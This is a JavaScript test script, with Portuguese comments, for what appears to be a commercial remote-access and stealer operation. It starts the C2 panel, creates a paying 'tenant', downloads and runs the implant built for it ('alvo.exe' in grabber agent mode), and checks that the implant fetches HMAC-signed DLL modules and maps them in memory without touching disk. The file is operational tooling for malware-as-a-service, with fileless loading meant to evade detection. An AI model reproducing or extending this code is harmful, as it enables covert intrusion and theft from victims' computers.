// language: JavaScript (ESM), file: painel/tools/test-module.mjs
// Prova o caminho de MODULOS EM MEMORIA:
//   - o painel entrega a DLL assinada com o segredo do implant;
//   - o agente baixa, confere o HMAC e mapeia sem tocar o disco;
//   - o modulo errado/ausente e recusado.
//
//   node tools/test-module.mjs

import { spawn } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8985 + Math.floor(Math.random() * 14);
const TOKEN = 'mod' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-mod-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const modOrigem = path.join(ROOT, 'data', 'modules', 'demo.dll');
  check('demo.dll disponivel no painel', fs.existsSync(modOrigem));
  if (fs.existsSync(modOrigem)) {
    fs.mkdirSync(path.join(DIR, 'modules'), { recursive: true });
    fs.copyFileSync(modOrigem, path.join(DIR, 'modules', 'demo.dll'));
  }

  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Modulo', days: 30 }),
    });
    const assinante = criado.corpo;
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + assinante.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));

    async function comando(tipo, payload = {}) {
      const p = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: tipo, payload }),
      });
      const rid = p.corpo && p.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }

    const manifesto = await json('/api/modules?token=' + TOKEN);
    const lista = (manifesto.corpo && manifesto.corpo.modules) || [];
    const demo = lista.find((m) => m.name === 'demo');
    const hashEsperado = crypto.createHash('sha256')
      .update(fs.readFileSync(path.join(DIR, 'modules', 'demo.dll'))).digest('hex');
    check('manifesto lista o modulo', Boolean(demo), lista.map((m) => m.name).join(','));
    check('manifesto traz sha256 correto', Boolean(demo && demo.sha256 === hashEsperado));

    if (id) {
      const r = await comando('module_load', { name: 'demo' });
      check('modulo carregou em memoria', Boolean(r && r.ok), r && r.error ? r.error : '');
      check('saida do modulo', Boolean(r && String(r.output || '').includes('modulo 2players')),
        r ? String(r.output || '').slice(0, 40) : '');
      const inexistente = await comando('module_load', { name: 'naoexiste' });
      check('modulo inexistente recusado', Boolean(inexistente && inexistente.ok === false));
      try { alvo.kill(); } catch { /* saiu */ }
    }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
